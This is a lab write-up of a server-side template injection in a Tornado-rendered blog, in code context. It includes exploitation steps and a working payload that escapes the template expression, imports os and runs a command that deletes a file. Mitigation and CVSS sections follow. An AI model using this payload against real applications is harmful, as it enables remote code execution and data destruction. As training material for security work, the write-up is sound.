# Title: Basic Server-Side Template Injection (Code Context)

# **Description**

The application uses the **Tornado** Python template engine to render blog post author names. A user preference (`blog-post-author-display`) allows customisation of how the name is displayed. This preference value is stored and later embedded **inside an already-open template expression** on the blog page — rather than as an isolated parameter — meaning the user input lands inside the template's code context, not a data context.

The key distinction from basic SSTI: the input doesn't need to open a new template tag. It is already inside one. The attacker must first **close the existing expression** with `}}`, then inject arbitrary template code, and re-enter a new expression block.

Vulnerable server-side rendering (Tornado):

```python
# Template fragment on the blog page:
{{ getattr(user, blog-post-author-display) }}

# After injecting: user.name}}{% import os %}{{os.system('...')}}
# Server evaluates:
{{ getattr(user, user.name) }}{% import os %}{{ os.system('rm /home/carlos/morale.txt') }}
```

The `}}` closes the original expression. `{% import os %}` imports the OS module. `{{os.system(...)}}` executes the command.

# **Steps to Exploit**

1. Log in with the provided credentials and post a comment on a blog post. Navigate to **account settings** and find the preferred name display option.
2. Change the preferred name to an arbitrary value and intercept the POST request in Burp Suite. Note the `blog-post-author-display` parameter.
3. Send the request to Repeater. Replace the parameter value with the context-escape + command execution payload:
   ```
   blog-post-author-display=user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')}}
   ```
4. Forward the request to save the setting.
5. Navigate to any blog post that shows a comment from your account. The template renders your display name preference, evaluating the injected code and executing the OS command.

# **Proof of Concept**

**Original POST body:**

```
blog-post-author-display=user.name
```

**Injected POST body:**

```
blog-post-author-display=user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')}}
```

**Resulting server-side template fragment (Tornado):**

```python
# Template source after substitution:
{{ getattr(user, user.name)}}{% import os %}{{os.system('rm /home/carlos/morale.txt')}}

# Execution:
# 1. getattr(user, user.name)  → renders the name normally
# 2. {% import os %}           → imports Python os module
# 3. os.system('rm ...')       → executes OS command, deletes the file
```

**Screenshot – Lab solved banner after the Tornado template evaluated the injected OS command:**

![Lab solved after template injection](<images/Basic server-side template injection (code context).png>)

# **Impact**

- Arbitrary Python code execution in the context of the web application process.
- Persistence possible by injecting code that installs a backdoor or establishes a reverse shell.
- Full access to environment variables, database credentials, session secrets, and application configuration.
- Stored variant: every user who views the blog post triggers the template code, meaning the payload fires repeatedly against multiple victims.
- In shared environments, potential lateral movement to co-hosted applications.

# **Mitigation / Remediation**

1. User input must never be placed into a template **source string** — it must only populate template **variables**. Separate the template from its data at the architecture level.
2. If dynamic display formats are required, implement them via a controlled allowlist (e.g., `full_name`, `first_name`) mapped server-side, not by passing the raw string to `getattr()` or embedding it in a template expression.
3. Use a sandboxed template engine or enable Tornado's template sandboxing to restrict module imports and dangerous built-ins.
4. Validate the `blog-post-author-display` parameter against a strict allowlist of known safe values before storing it.
5. Apply the principle of least privilege to the web application's OS user — it should have no ability to read or write files in other users' home directories.

# **CVSS Score**

CVSS v3.1 Score: **9.9 (Critical)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable via a standard HTTP POST from any network location |
| Attack Complexity | Low | Context escape and injection pattern are well-understood; no special timing required |
| Privileges Required | Low | Requires a registered account to post comments and access settings |
| User Interaction | None | The attacker triggers the payload by viewing the blog post themselves |
| Scope | Changed | Template execution escapes the application sandbox into the OS layer |
| Confidentiality | High | Full access to environment, secrets, and filesystem |
| Integrity | High | Arbitrary file deletion demonstrated; write access follows |
| Availability | High | Attacker can terminate the application or destroy data |
